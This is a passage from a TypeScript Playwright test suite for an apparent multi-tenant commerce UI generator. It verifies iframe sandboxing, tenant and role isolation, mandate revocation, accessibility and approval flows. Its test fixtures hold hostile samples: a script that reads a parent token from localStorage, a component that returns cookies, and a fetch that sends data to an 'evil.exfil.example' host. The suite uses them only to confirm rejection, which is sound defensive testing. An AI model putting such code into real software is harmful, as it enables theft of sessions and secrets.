/**
 * Real-browser Playwright + Chromium + axe-core verification suite for Phase 4 Glass Platform:
 * - (A4) Hostile generated UI rejection, strict iframe origin="null" isolation, cross-tenant denial, mid-flow mandate revocation, invalid verb denial
 * - Controlled Workspace Renderer in Veyndo Admin Studio + Trusted Host Shell, and one action above a mandate's threshold that a second employee approves there
 * - `same_generator_two_worlds`: (a) DTC Retail in 3 visual directions (editorial/utilitarian/expressive) + (b) Non-shop Equipment Fleet & Holdout Foreign Wasm models across Desktop (1280x800) & Mobile (375x812) + Embed surface, all verified with real axe-core & server-verified OperationReceipts surviving full browser reload.
 */
import assert from "node:assert/strict";
import fs from "node:fs";
import path from "node:path";

type Login = { email: string; password: string };

type TenantFixture = {
  id: string;
  email: string;
  password: string;
  token: string;
  modelId: string;
  offerId: string;
  shopper: Login;
  approver?: Login;
};

type GlassFixture = {
  base: string;
  axePath: string;
  dtcTenant: TenantFixture;
  fleetTenant: TenantFixture;
  holdoutTenant: TenantFixture;
  revokedPrincipalId: string;
  summaryOut?: string;
};

function findPlaywrightCorePath(): string {
  if (process.env.BROWSER_MODULE && fs.existsSync(process.env.BROWSER_MODULE)) {
    return process.env.BROWSER_MODULE;
  }
  const home = process.env.HOME || "/Users/stefanhamann";
  const linksDir = path.join(home, "Library/Caches/ms-playwright/.links");
  if (fs.existsSync(linksDir)) {
    for (const file of fs.readdirSync(linksDir)) {
      const target = fs.readFileSync(path.join(linksDir, file), "utf8").trim();
      for (const candidate of [
        path.join(target, "index.mjs"),
        path.join(target, "index.js"),
      ]) {
        if (fs.existsSync(candidate)) {
          return candidate;
        }
      }
    }
  }
  throw new Error(
    "Could not locate playwright-core module; set BROWSER_MODULE",
  );
}

function findChromiumExecutable(): string | undefined {
  const home = process.env.HOME || "/Users/stefanhamann";
  const cacheDir = path.join(home, "Library/Caches/ms-playwright");
  if (!fs.existsSync(cacheDir)) return undefined;
  const entries = fs.readdirSync(cacheDir).sort().reverse();
  for (const name of entries) {
    if (name.startsWith("chromium_headless_shell-")) {
      const baseDir = path.join(cacheDir, name);
      for (const sub of fs.readdirSync(baseDir)) {
        const exe = path.join(baseDir, sub, "chrome-headless-shell");
        if (fs.existsSync(exe)) return exe;
      }
    }
  }
  for (const name of entries) {
    if (name.startsWith("chromium-")) {
      const baseDir = path.join(cacheDir, name);
      for (const sub of fs.readdirSync(baseDir)) {
        const exe = path.join(
          baseDir,
          sub,
          "Google Chrome for Testing.app/Contents/MacOS/Google Chrome for Testing",
        );
        if (fs.existsSync(exe)) return exe;
      }
    }
  }
  return undefined;
}

async function httpJson(
  base: string,
  route: string,
  tenant: TenantFixture,
  body?: unknown,
  method?: string,
  extraHeaders?: Record<string, string>,
): Promise<{ status: number; json: Record<string, any> }> {
  const res = await fetch(`${base}${route}`, {
    method: method ?? (body !== undefined ? "POST" : "GET"),
    headers: {
      "Content-Type": "application/json",
      Authorization: `Bearer ${tenant.token}`,
      "x-tenant": tenant.id,
      ...(extraHeaders ?? {}),
    },
    body: body === undefined ? undefined : JSON.stringify(body),
  });
  const text = await res.text();
  let parsed: Record<string, any>;
  try {
    parsed = JSON.parse(text);
  } catch {
    parsed = { raw: text };
  }
  return { status: res.status, json: parsed };
}

async function runAxeAudit(
  target: { addScriptTag: Function; evaluate: Function },
  axePath: string,
  label: string,
  contextSelector?: string,
  scriptUrl?: string,
) {
  const axeSource = fs.readFileSync(axePath, "utf8");
  const alreadyLoaded = await target.evaluate(() =>
    Boolean((globalThis as any).axe),
  );
  if (!alreadyLoaded) {
    if (scriptUrl) {
      await target.addScriptTag({ url: scriptUrl });
    } else {
      await target.addScriptTag({ content: axeSource });
    }
  }
  const results = await target.evaluate((sel?: string) => {
    const axe = (globalThis as any).axe;
    return sel
      ? axe.run(document.querySelector(sel) ?? document)
      : axe.run(document);
  }, contextSelector);
  const violations = (results?.violations ?? []) as Array<{
    id: string;
    impact?: string;
    description: string;
    nodes: Array<{ target: string[]; failureSummary?: string }>;
  }>;
  if (violations.length > 0) {
    const summary = violations
      .map(
        (v) =>
          `${v.id} (${v.impact ?? "unknown"}): ${v.description} -> ${v.nodes
            .slice(0, 2)
            .map((n) => `${n.target.join(" ")}: ${n.failureSummary ?? ""}`)
            .join(" | ")}`,
      )
      .join("\n");
    assert.equal(
      violations.length,
      0,
      `axe-core failed for ${label} with ${violations.length} violations:\n${summary}`,
    );
  }
}

async function getIsolatedFrame(page: any): Promise<any> {
  const el = page.locator('[data-testid="isolated-glass-iframe"]');
  await el.waitFor({ state: "visible" });
  const handle = await el.elementHandle();
  assert.ok(handle, "isolated-glass-iframe element handle missing");
  const frame = await handle.contentFrame();
  assert.ok(frame, "isolated-glass-iframe Frame missing");
  return frame;
}

async function dismissPrivacyIfPresent(page: any) {
  const banner = page.getByRole("dialog", {
    name: /Datenschutzauswahl|Privacy/i,
  });
  const btn = banner.getByRole("button", {
    name: /Optionales ablehnen|Decline optional/i,
  });
  if (
    await btn.click({ timeout: 2500 }).then(
      () => true,
      () => false,
    )
  ) {
    await banner.waitFor({ state: "hidden", timeout: 3000 }).catch(() => {});
  }
}

// Committing needs a signed-in shopper; the shell sends their session, the frame never sees it.
async function signInShopper(page: any, tenant: TenantFixture) {
  const status = await page.evaluate(
    async ({ id, shopper }: Pick<TenantFixture, "id" | "shopper">) => {
      const post = (path: string, body: object, cart = "") =>
        fetch(path, {
          method: "POST",
          headers: {
            "Content-Type": "application/json",
            "x-tenant": id,
            "x-veyndo-customer-session": "1",
            ...(cart ? { "sw-context-token": cart } : {}),
          },
          body: JSON.stringify(body),
        });
      const cart = await (await post("/store-api/checkout/cart", {})).json();
      return (await post("/store-api/account/login", shopper, cart.token))
        .status;
    },
    { id: tenant.id, shopper: tenant.shopper },
  );
  assert.equal(status, 200);
  await page.reload({ waitUntil: "networkidle" });
  await dismissPrivacyIfPresent(page);
}

/** Signs in to the Studio and opens the controlled workspace. */
async function openStudioWorkspace(
  page: any,
  fixture: GlassFixture,
  login: Login,
) {
  const studio = `${fixture.base}/?shop=${fixture.dtcTenant.id}`;
  await page.goto(`${studio}#merchant`, { waitUntil: "networkidle" });
  await page.getByRole("textbox", { name: /E-Mail|Email/i }).fill(login.email);
  await page
    .getByRole("textbox", { name: /^Passwort|^Password/i })
    .fill(login.password);
  await page
    .getByRole("button", { name: /^Anmelden$|^Sign in$/i })
    .last()
    .click();
  await page.getByRole("button", { name: /Abmelden|Sign out/i }).waitFor();
  await page.goto(`${studio}&studio=modularCommerce#merchant`, {
    waitUntil: "domcontentloaded",
  });
}

/** The owner's action exceeds the threshold of the owner's mandate, waits in the mandate queue, and runs once after a second employee approved it. */
async function approveInStudio(
  browser: any,
  fixture: GlassFixture,
  ownerPage: any,
) {
  const shop = fixture.dtcTenant;
  assert.ok(shop.approver, "the suite invites a second employee");
  const limited = await httpJson(
    fixture.base,
    "/api/merchant/commerce/eis/setup",
    shop,
    {
      mandates: [
        {
          id: "mandate-self",
          principalId: "@self",
          role: "merchant",
          allowedActions: ["*"],
          approvalThresholdMinor: 100,
          active: true,
        },
      ],
    },
  );
  assert.equal(limited.status, 200, JSON.stringify(limited.json));
  const quoted = await httpJson(
    fixture.base,
    "/api/merchant/commerce/eis/execute",
    shop,
    {
      verb: "request_quote",
      idempotencyKey: "approval-quote",
      args: {
        offerId: shop.offerId,
        offerVersion: 1,
        valuationInput: {
          selectionKey: shop.offerId,
          unitMinor: 2500,
          quantity: 1,
          usageUnits: 0,
          taxBps: 0,
          currency: "EUR",
        },
      },
    },
  );
  assert.equal(quoted.status, 200, JSON.stringify(quoted.json));

  const card = ownerPage.locator(
    '[data-testid="controlled-workspace-renderer"]',
  );
  const refresh = card.locator('[data-testid="controlled-refresh-btn"]');
  await refresh.click();
  const commit = card.locator('[data-action-id="commit_agreement"]');
  await commit.locator("summary").click();
  await commit
    .locator("details input")
    .fill(JSON.stringify({ quoteId: quoted.json.result.quote.id }));
  const run = async () => {
    const answer = ownerPage.waitForResponse((r: any) =>
      r.url().endsWith("/commerce/eis/execute"),
    );
    await commit.getByRole("button").last().click();
    return (await answer).status() as number;
  };
  const refused = await run();
  assert.equal(refused, 403, "above the threshold the action waits");
  const own = card.locator('[data-testid="mandate-queue"] li');
  await own.first().waitFor();
  assert.equal(await own.count(), 1);
  assert.equal(await own.getAttribute("data-approval-state"), "requested");
  assert.equal(
    await own.getByRole("button").count(),
    0,
    "nobody approves their own action",
  );

  const context = await browser.newContext({
    viewport: { width: 1280, height: 800 },
  });
  const page = await context.newPage();
  page.setDefaultTimeout(20000);
  await openStudioWorkspace(page, fixture, shop.approver);
  const open = page.locator('[data-testid="mandate-queue"] li');
  await open.first().waitFor();
  const approval = page.waitForResponse((r: any) =>
    r.url().endsWith("/commerce/eis/execute"),
  );
  await open.getByRole("button").click();
  assert.equal((await approval).status(), 200);
  await page
    .locator('[data-testid="mandate-queue"] li[data-approval-state="approved"]')
    .waitFor();
  await context.close();

  // The form kept the digest the refusal named, so the owner only runs the action again.
  const passed = await run();
  assert.equal(passed, 200, "the approved action runs");
  await card
    .locator('[data-testid="controlled-receipt"]')
    .getByText("kernel.agreement.committed")
    .first()
    .waitFor();
  await own.first().waitFor({ state: "detached" });
  return { refused, passed, approvals: 1 };
}

async function main() {
  const fixturePath = process.env.GLASS_FIXTURE;
  assert.ok(fixturePath, "GLASS_FIXTURE path env var required");
  const fixture = JSON.parse(
    fs.readFileSync(fixturePath, "utf8"),
  ) as GlassFixture;
  assert.match(
    fixture.base,
    /^http:\/\/127\.0\.0\.1:\d+$/,
    "loopback base required",
  );
  assert.ok(
    fs.existsSync(fixture.axePath),
    `axe-core missing at ${fixture.axePath}`,
  );

  const pwModulePath = findPlaywrightCorePath();
  const pw = await import(pwModulePath);
  const chromium = pw.chromium ?? pw.default?.chromium;
  assert.ok(chromium, "chromium driver not exported by playwright-core");
  const bundledExe =
    typeof chromium.executablePath === "function"
      ? chromium.executablePath()
      : "";
  const executablePath =
    bundledExe && fs.existsSync(bundledExe)
      ? bundledExe
      : findChromiumExecutable();

  const browser = await chromium.launch({
    headless: true,
    ...(executablePath ? { executablePath } : {}),
  });

  const evidence: Record<string, any> = {
    a4HostileAndIsolation: {},
    twoWorlds: { dtcDirections: [], fleet: {}, holdoutWasm: {} },
    adminControlledRenderer: {},
    embedSurface: {},
  };

  try {
    // -------------------------------------------------------------------------
    // 1. (A4) Hostile UI, Sandbox Isolation, Role Separation, Cross-Tenant & Scope Revocation
    // -------------------------------------------------------------------------
    const hostileVectors = [
      {
        name: "parent_storage_escape",
        files: {
          "dist/index.html":
            '<html><body><script>const x = window.parent.localStorage.getItem("rac-token");</script></body></html>',
        },
      },
      {
        name: "cookie_and_fs_exfil",
        files: {
          "src/Evil.tsx":
            'import fs from "node:fs"; export function E(){ return document.cookie + "sk_live_abc"; }',
        },
      },
      {
        name: "egress_violation",
        files: {
          "src/Beacon.tsx":
            'export function B(){ return fetch("https://evil.exfil.example/steal"); }',
        },
      },
    ];

    for (const vec of hostileVectors) {
      const res = await httpJson(
        fixture.base,
        "/api/merchant/commerce/glass/runs",
        fixture.dtcTenant,
        {
          role: "builder",
          modelLockId: fixture.dtcTenant.modelId,
          directionId: "editorial",
          surface: "storefront",
          sandboxDriver: "e2b-compatible",
          customFiles: vec.files,
        },
      );
      assert.equal(
        res.status,
        400,
        `hostile vector ${vec.name} should return 400`,
      );
    }

    // Role separation: operator denied builder codegen; builder denied CAS promotion/rollback
    const opCodegen = await httpJson(
      fixture.base,
      "/api/merchant/commerce/glass/runs",
      fixture.dtcTenant,
      {
        role: "operator",
        modelLockId: fixture.dtcTenant.modelId,
        directionId: "editorial",
        surface: "storefront",
      },
    );
    assert.equal(
      opCodegen.status,
      403,
      "operator must not execute builder codegen",
    );

    const genEditorial = await httpJson(
      fixture.base,
      "/api/merchant/commerce/glass/runs",
      fixture.dtcTenant,
      {
        role: "builder",
        modelLockId: fixture.dtcTenant.modelId,
        brandName: "NordAtelier DTC",
        directionId: "editorial",
        surface: "storefront",
        sandboxDriver: "e2b-compatible",
      },
    );
    assert.equal(genEditorial.status, 200, JSON.stringify(genEditorial.json));
    const edDigest = genEditorial.json.artifact.digest as string;

    const builderPromote = await httpJson(
      fixture.base,
      "/api/merchant/commerce/glass/promote",
      fixture.dtcTenant,
      {
        role: "builder",
        surface: "storefront",
        expectedActiveDigest: null,
        candidateDigest: edDigest,
      },
    );
    assert.equal(
      builderPromote.status,
      403,
      "builder must not promote deployments",
    );

    const opPromote = await httpJson(
      fixture.base,
      "/api/merchant/commerce/glass/promote",
      fixture.dtcTenant,
      {
        role: "operator",
        surface: "storefront",
        expectedActiveDigest: null,
        candidateDigest: edDigest,
      },
    );
    assert.equal(opPromote.status, 200, JSON.stringify(opPromote.json));

    // Verify frame endpoint works cleanly without x-tenant header
    const frameResp = await fetch(
      `${fixture.base}/store-api/commerce/glass/frame/${fixture.dtcTenant.id}/storefront/${edDigest}?shop=${fixture.dtcTenant.id}`,
    );
    const frameBody = await frameResp.text();
    assert.equal(
      frameResp.status,
      200,
      `glass frame HTTP ${frameResp.status}: ${frameBody}`,
    );
    assert.ok(
      frameBody.includes("actions-root"),
      "glass frame missing actions-root",
    );

    // Cross-tenant isolation check (fleetTenant token hitting dtcTenant header)
    const crossTenant = await httpJson(
      fixture.base,
      "/api/merchant/commerce/glass/artifacts",
      fixture.fleetTenant,
      undefined,
      "GET",
      { "x-tenant": fixture.dtcTenant.id },
    );
    assert.ok(
      crossTenant.status === 401 || crossTenant.status === 403,
      `cross-tenant read must fail, got ${crossTenant.status}`,
    );

    // Invalid EIS verb rejected before any DB write
    const badVerb = await httpJson(
      fixture.base,
      "/api/merchant/commerce/eis/execute",
      fixture.dtcTenant,
      {
        verb: "nonexistent_evil_verb",
        args: {},
        idempotencyKey: "a4-bad-verb",
      },
    );
    assert.equal(
      badVerb.status,
      400,
      "unknown EIS verb must be rejected with 400",
    );

    // Mid-flow mandate revocation check for dedicated revocable principal
    const beforeRevoke = await httpJson(
      fixture.base,
      "/api/merchant/commerce/eis/execute",
      fixture.dtcTenant,
      {
        verb: "request_quote",
        principalId: fixture.revokedPrincipalId,
        idempotencyKey: "a4-before-revoke",
        args: {
          offerId: fixture.dtcTenant.offerId,
          offerVersion: 1,
          valuationInput: {
            selectionKey: fixture.dtcTenant.offerId,
            unitMinor: 1900,
            quantity: 1,
            usageUnits: 0,
            taxBps: 1900,
            currency: "EUR",
          },
        },
      },
    );
    assert.equal(
      beforeRevoke.status,
      200,
      "revocable principal allowed before revoke",
    );
    const preRevokeQuoteId = beforeRevoke.json.result.quote.id as string;

    const revokeRes = await httpJson(
      fixture.base,
      "/api/merchant/commerce/eis/setup",
      fixture.dtcTenant,
      {
        revokeMandates: [`mandate-${fixture.revokedPrincipalId}`],
      },
    );
    assert.equal(revokeRes.status, 200, JSON.stringify(revokeRes.json));

    const afterRevoke = await httpJson(
      fixture.base,
      "/api/merchant/commerce/eis/execute",
      fixture.dtcTenant,
      {
        verb: "commit_agreement",
        principalId: fixture.revokedPrincipalId,
        idempotencyKey: "a4-after-revoke",
        args: { quoteId: preRevokeQuoteId },
      },
    );
    assert.equal(
      afterRevoke.status,
      403,
      "revoked mandate must block mid-flow commit with 403",
    );

    // Live browser sandbox origin="null" & DOM boundary proof on isolated iframe
    const a4Ctx = await browser.newContext({
      viewport: { width: 1280, height: 800 },
    });
    const a4Page = await a4Ctx.newPage();
    a4Page.setDefaultTimeout(20000);
    await a4Page.goto(
      `${fixture.base}/?shop=${fixture.dtcTenant.id}#commerce-flow`,
      {
        waitUntil: "networkidle",
      },
    );
    await dismissPrivacyIfPresent(a4Page);
    await a4Page.evaluate(() => {
      try {
        localStorage.setItem("rac-secret-probe", "top-secret-parent-token");
      } catch {}
    });
    const iframeEl = a4Page.locator('[data-testid="isolated-glass-iframe"]');
    await iframeEl.waitFor({ state: "visible" });
    const sandboxAttr = await iframeEl.getAttribute("sandbox");
    assert.equal(sandboxAttr, "allow-scripts allow-forms");
    const a4Frame = await getIsolatedFrame(a4Page);
    await a4Frame.locator("#actions-root").waitFor({ state: "visible" });

    const domIsolation = await a4Frame.evaluate(() => {
      let parentAccessError = "";
      try {
        const val = (window.parent as any).localStorage.getItem(
          "rac-secret-probe",
        );
        parentAccessError = `LEAKED:${val}`;
      } catch (e: any) {
        parentAccessError = e?.name || String(e);
      }
      let cookieAccessError = "";
      try {
        cookieAccessError =
          document.cookie === "" ? "empty" : `LEAKED:${document.cookie}`;
      } catch (e: any) {
        cookieAccessError = e?.name || String(e);
      }
      return {
        origin: window.origin,
        cookieAccessError,
        parentAccessError,
      };
    });
    assert.equal(
      domIsolation.origin,
      "null",
      "sandboxed iframe must have opaque origin 'null'",
    );
    assert.ok(
      domIsolation.cookieAccessError === "SecurityError" ||
        domIsolation.cookieAccessError === "empty",
      `sandboxed iframe must block cookie reads, got ${domIsolation.cookieAccessError}`,
    );
    assert.equal(
      domIsolation.parentAccessError,
      "SecurityError",
      "parent DOM/localStorage read from iframe must throw SecurityError",
    );
    await a4Ctx.close();

    evidence.a4HostileAndIsolation = {
      hostileVectorsRejected: hostileVectors.length,
      roleSeparationEnforced: true,
      crossTenantStatus: crossTenant.status,
      revokedMandateStatus: afterRevoke.status,
      iframeSandboxAttr: sandboxAttr,
      iframeOrigin: domIsolation.origin,
      cookieIsolation: domIsolation.cookieAccessError,
      parentStorageError: domIsolation.parentAccessError,
    };

    // -------------------------------------------------------------------------
    // 2. same_generator_two_worlds:
    //    (a) DTC Storefront in 3 directions (editorial / utilitarian / expressive)
    //        across Desktop (1280x800) + Mobile (375x812) + axe-core + reload receipt
    //    (b) Non-shop Equipment Fleet + Holdout Foreign Wasm (0 catalog/customers)
    // -------------------------------------------------------------------------
    const dtcBgColors = new Set<string>();
    const directions = ["editorial", "utilitarian", "expressive"] as const;
    let currentExpectedActive: string | null = edDigest;

    for (const dir of directions) {
      let dirDigest = edDigest;
      if (dir !== "editorial") {
        const gen = await httpJson(
          fixture.base,
          "/api/merchant/commerce/glass/runs",
          fixture.dtcTenant,
          {
            role: "builder",
            modelLockId: fixture.dtcTenant.modelId,
            brandName: "NordAtelier DTC",
            directionId: dir,
            surface: "storefront",
            sandboxDriver: "e2b-compatible",
          },
        );
        assert.equal(gen.status, 200, JSON.stringify(gen.json));
        dirDigest = gen.json.artifact.digest as string;
        const prom = await httpJson(
          fixture.base,
          "/api/merchant/commerce/glass/promote",
          fixture.dtcTenant,
          {
            role: "operator",
            surface: "storefront",
            expectedActiveDigest: currentExpectedActive,
            candidateDigest: dirDigest,
          },
        );
        assert.equal(prom.status, 200, JSON.stringify(prom.json));
        currentExpectedActive = dirDigest;
      }

      const viewportResults: Array<Record<string, any>> = [];
      for (const vp of [
        { name: "desktop", width: 1280, height: 800 },
        { name: "mobile", width: 375, height: 812 },
      ]) {
        const ctx = await browser.newContext({
          viewport: { width: vp.width, height: vp.height },
        });
        const page = await ctx.newPage();
        page.setDefaultTimeout(20000);
        await page.goto(
          `${fixture.base}/?shop=${fixture.dtcTenant.id}#commerce-flow`,
          {
            waitUntil: "networkidle",
          },
        );
        await dismissPrivacyIfPresent(page);
        if (dir === "expressive" && vp.name === "desktop")
          await signInShopper(page, fixture.dtcTenant);
        const frame = await getIsolatedFrame(page);
        await frame
          .locator(`.vy-shell[data-direction="${dir}"]`)
          .waitFor({ state: "visible" });

        await runAxeAudit(frame, fixture.axePath, `dtc-${dir}-${vp.name}`);
        const metrics = await frame.evaluate(() => {
          const cs = getComputedStyle(document.body);
          return {
            bg: cs.backgroundColor,
            fg: cs.color,
            font: cs.fontFamily,
            scrollWidth: document.documentElement.scrollWidth,
            innerWidth: window.innerWidth,
          };
        });
        assert.ok(
          metrics.scrollWidth <= metrics.innerWidth,
          `horizontal overflow in dtc-${dir}-${vp.name}: ${metrics.scrollWidth} > ${metrics.innerWidth}`,
        );
        dtcBgColors.add(metrics.bg);

        let agreementIdAfterReload: string | null = null;
        if (dir === "expressive" && vp.name === "desktop") {
          // Execute Request Quote -> Commit Agreement inside isolated iframe -> full browser reload!
          const quoteBtn = frame
            .locator('[data-action-id^="request_quote:"]')
            .first();
          await quoteBtn.click();
          await frame
            .locator('[data-testid="glass-receipt"]')
            .waitFor({ state: "visible" });
          // Wait via frame evaluation for quote result in #receipt-out
          await frame.waitForFunction(() => {
            const el = document.querySelector('[data-testid="glass-receipt"]');
            return (
              el &&
              el.textContent &&
              el.textContent.includes("kernel.quote.created")
            );
          });
          const commitBtn = frame
            .locator('[data-action-id="commit_agreement"]')
            .first();
          await commitBtn.click();
          await frame.waitForFunction(() => {
            const el = document.querySelector('[data-testid="glass-receipt"]');
            return (
              el &&
              el.textContent &&
              el.textContent.includes("kernel.agreement.committed")
            );
          });
          const preCommitText = await frame
            .locator('[data-testid="glass-receipt"]')
            .textContent();
          const preCommitJson = JSON.parse(preCommitText || "{}");
          agreementIdAfterReload = preCommitJson.result?.agreement?.id ?? null;
          assert.ok(
            agreementIdAfterReload,
            "agreement ID missing in pre-reload receipt",
          );

          // Full page reload in Chromium and verify server-reloaded receipt from PostgreSQL!
          await page.reload({ waitUntil: "networkidle" });
          await dismissPrivacyIfPresent(page);
          const reloadedBox = page.locator(
            '[data-testid="trusted-reloaded-receipt"]',
          );
          await reloadedBox.waitFor({ state: "visible" });
          const reloadedText = await reloadedBox.textContent();
          const reloadedJson = JSON.parse(reloadedText || "{}");
          assert.equal(reloadedJson.reloadedFromServer, true);
          assert.equal(
            reloadedJson.persistedAgreementId,
            agreementIdAfterReload,
          );
          assert.ok(
            reloadedJson.persistedLedger?.conservedNetByUnit,
            "persisted ledger missing after browser reload",
          );
          const reloadedFrame = await getIsolatedFrame(page);
          await reloadedFrame.waitForFunction((aid: string) => {
            const el = document.querySelector('[data-testid="glass-receipt"]');
            return (
              el &&
              el.textContent &&
              el.textContent.includes(aid) &&
              el.textContent.includes("reloadedFromServer")
            );
          }, agreementIdAfterReload);
        }

        await ctx.close();
        viewportResults.push({ ...vp, ...metrics, agreementIdAfterReload });
      }
      evidence.twoWorlds.dtcDirections.push({
        direction: dir,
        digest: dirDigest,
        viewports: viewportResults,
      });
    }
    assert.equal(
      dtcBgColors.size,
      3,
      `expected 3 distinct DTC visual palettes, got ${Array.from(dtcBgColors).join(", ")}`,
    );

    // Non-shop worlds driven by exact same unchanged Glass generator!
    for (const nonShop of [
      {
        key: "fleet",
        tenant: fixture.fleetTenant,
        brand: "Alpine Heavy Fleet",
        direction: "utilitarian",
        evaluator: "eval.linear",
      },
      {
        key: "holdoutWasm",
        tenant: fixture.holdoutTenant,
        brand: "Holdout Telemetry",
        direction: "editorial",
        evaluator: "val.holdout_glass_wasm",
      },
    ]) {
      const gen = await httpJson(
        fixture.base,
        "/api/merchant/commerce/glass/runs",
        nonShop.tenant,
        {
          role: "builder",
          modelLockId: nonShop.tenant.modelId,
          brandName: nonShop.brand,
          directionId: nonShop.direction,
          surface: "storefront",
          sandboxDriver: "e2b-compatible",
        },
      );
      assert.equal(gen.status, 200, JSON.stringify(gen.json));
      const artDigest = gen.json.artifact.digest as string;
      const prom = await httpJson(
        fixture.base,
        "/api/merchant/commerce/glass/promote",
        nonShop.tenant,
        {
          role: "operator",
          surface: "storefront",
          expectedActiveDigest: null,
          candidateDigest: artDigest,
        },
      );
      assert.equal(prom.status, 200, JSON.stringify(prom.json));

      // Desktop interactive + reload + Mobile responsiveness + axe-core
      const mCtx = await browser.newContext({
        viewport: { width: 375, height: 812 },
      });
      const mPage = await mCtx.newPage();
      await mPage.goto(
        `${fixture.base}/?shop=${nonShop.tenant.id}#commerce-flow`,
        { waitUntil: "networkidle" },
      );
      await dismissPrivacyIfPresent(mPage);
      const mFrame = await getIsolatedFrame(mPage);
      await mFrame.locator("#actions-root").waitFor({ state: "visible" });
      await runAxeAudit(mFrame, fixture.axePath, `${nonShop.key}-mobile`);
      const mOverflow = await mFrame.evaluate(
        () => document.documentElement.scrollWidth <= window.innerWidth,
      );
      assert.equal(mOverflow, true, `${nonShop.key} mobile overflow detected`);
      await mCtx.close();

      const dCtx = await browser.newContext({
        viewport: { width: 1280, height: 800 },
      });
      const dPage = await dCtx.newPage();
      await dPage.goto(
        `${fixture.base}/?shop=${nonShop.tenant.id}#commerce-flow`,
        { waitUntil: "networkidle" },
      );
      await dismissPrivacyIfPresent(dPage);
      await signInShopper(dPage, nonShop.tenant);
      const dFrame = await getIsolatedFrame(dPage);
      await dFrame.locator("#actions-root").waitFor({ state: "visible" });
      await runAxeAudit(dFrame, fixture.axePath, `${nonShop.key}-desktop`);

      await dFrame
        .locator('[data-action-id^="request_quote:"]')
        .first()
        .click();
      await dFrame.waitForFunction(() => {
        const el = document.querySelector('[data-testid="glass-receipt"]');
        return (
          el &&
          el.textContent &&
          el.textContent.includes("kernel.quote.created")
        );
      });
      const quoted = JSON.parse(
        (await dFrame.locator('[data-testid="glass-receipt"]').textContent()) ||
          "{}",
      );
      assert.equal(quoted.result.valuationPort.portId, nonShop.evaluator);
      await dFrame
        .locator('[data-action-id="commit_agreement"]')
        .first()
        .click();
      await dFrame.waitForFunction(() => {
        const el = document.querySelector('[data-testid="glass-receipt"]');
        return (
          el &&
          el.textContent &&
          el.textContent.includes("kernel.agreement.committed")
        );
      });
      const recJson = JSON.parse(
        (await dFrame.locator('[data-testid="glass-receipt"]').textContent()) ||
          "{}",
      );
      const agrId = recJson.result?.agreement?.id as string;
      assert.ok(agrId, `${nonShop.key} missing agreementId`);

      // Full page reload -> server-verified persisted receipt & ledger!
      await dPage.reload({ waitUntil: "networkidle" });
      await dismissPrivacyIfPresent(dPage);
      const relBox = dPage.locator('[data-testid="trusted-reloaded-receipt"]');
      await relBox.waitFor({ state: "visible" });
      const relJson = JSON.parse((await relBox.textContent()) || "{}");
      assert.equal(relJson.reloadedFromServer, true);
      assert.equal(relJson.persistedAgreementId, agrId);
      assert.ok(relJson.persistedLedger?.conservedNetByUnit);
      await dCtx.close();

      evidence.twoWorlds[nonShop.key] = {
        digest: artDigest,
        agreementId: agrId,
        reloadedFromServer: true,
        axeViolations: 0,
      };
    }

    // -------------------------------------------------------------------------
    // 3. Controlled Workspace Renderer in Admin Studio + Embed surface
    // -------------------------------------------------------------------------
    const adminCtx = await browser.newContext({
      viewport: { width: 1280, height: 800 },
    });
    const adminPage = await adminCtx.newPage();
    adminPage.setDefaultTimeout(20000);
    await adminPage.route("**/assets/__axe.min.js", async (route: any) => {
      await route.fulfill({
        status: 200,
        contentType: "application/javascript",
        body: fs.readFileSync(fixture.axePath, "utf8"),
      });
    });
    await openStudioWorkspace(adminPage, fixture, fixture.dtcTenant);
    const controlledCard = adminPage.locator(
      '[data-testid="controlled-workspace-renderer"]',
    );
    await controlledCard.waitFor({ state: "visible" });
    await runAxeAudit(
      adminPage,
      fixture.axePath,
      "admin-controlled-renderer",
      '[data-testid="controlled-workspace-renderer"]',
      "/assets/__axe.min.js",
    );
    await runAxeAudit(
      adminPage,
      fixture.axePath,
      "admin-trusted-shell",
      '[data-testid="trusted-host-shell"]',
      "/assets/__axe.min.js",
    );

    const adminEisLogs: Array<{ url: string; status: number; body: string }> =
      [];
    adminPage.on("response", async (resp: any) => {
      const u = resp.url();
      if (u.includes("/commerce/eis/")) {
        adminEisLogs.push({
          url: u,
          status: resp.status(),
          body: (await resp.text().catch(() => "")).slice(0, 400),
        });
      }
    });
    await adminPage
      .locator('[data-testid="controlled-refresh-btn"]')
      .click()
      .catch(() => {});
    const execInspectBtn = controlledCard
      .locator('[data-action-id="inspect_project_lock"] button')
      .first();
    try {
      await execInspectBtn.waitFor({ state: "visible", timeout: 10000 });
    } catch (e) {
      const cardText = await controlledCard.innerText().catch(() => "");
      throw new Error(
        `Missing inspect_project_lock btn: ${String(e)}\nCARD: ${cardText.slice(0, 600)}\nLOGS: ${JSON.stringify(adminEisLogs)}`,
      );
    }
    await execInspectBtn.click();
    const controlledReceipt = adminPage.locator(
      '[data-testid="controlled-receipt"]',
    );
    await controlledReceipt.waitFor({ state: "visible" });
    const cReceiptTxt = await controlledReceipt.textContent();
    assert.ok(cReceiptTxt && cReceiptTxt.includes("inspect_project_lock"));
    // Publish through Studio and independently read back the same revision from the buyer API.
    {
      const composer = adminPage.locator(
        'section[aria-label="Combine business models"],section[aria-label="Geschäftsmodelle kombinieren"]',
      );
      const checks = composer.getByRole("checkbox");
      await checks.nth(1).waitFor();
      await checks.nth(0).check();
      await checks.nth(1).check();
      await composer
        .getByLabel(/Model ID|Modell-ID/i)
        .fill("browser-composition");
      const req = () =>
        adminPage.waitForResponse((response: any) =>
          response.url().endsWith("/models/compile"),
        );
      const preview = req();
      await composer
        .getByRole("button", {
          name: /Generate and review|Erstellen und prüfen/,
        })
        .click();
      assert.equal((await preview).status(), 200);
      const publish = composer.getByRole("button", {
        name: /Publish combined offer|Gemeinsames Angebot veröffentlichen/,
      });
      await publish.waitFor();
      assert.equal(await composer.locator("details").count(), 4);
      const saved = req();
      await publish.click();
      const res = await saved;
      assert.equal(res.status(), 200);
      const publishedOffer = await res.json();
      assert.equal(publishedOffer.rootId, "browser-composition");
      await adminPage.reload();
      await composer
        .getByText(/browser-composition/)
        .first()
        .waitFor();
      const models = await adminPage.request.get(
        fixture.base + "/store-api/commerce/models",
        { headers: { "x-tenant": fixture.dtcTenant.id } },
      );
      const model = (await models.json()).models.find(
        (m: any) => m.id === "browser-composition",
      );
      assert.equal(model.digest, publishedOffer.digest);

      assert.ok(model.offerPlan.lines.length >= 2);
      evidence.studioComposition = {
        version: model.version,
        lines: model.offerPlan.lines.length,
        surfaces: 4,
      };
    }
    evidence.approvalInStudio = await approveInStudio(
      browser,
      fixture,
      adminPage,
    );
    await adminCtx.close();
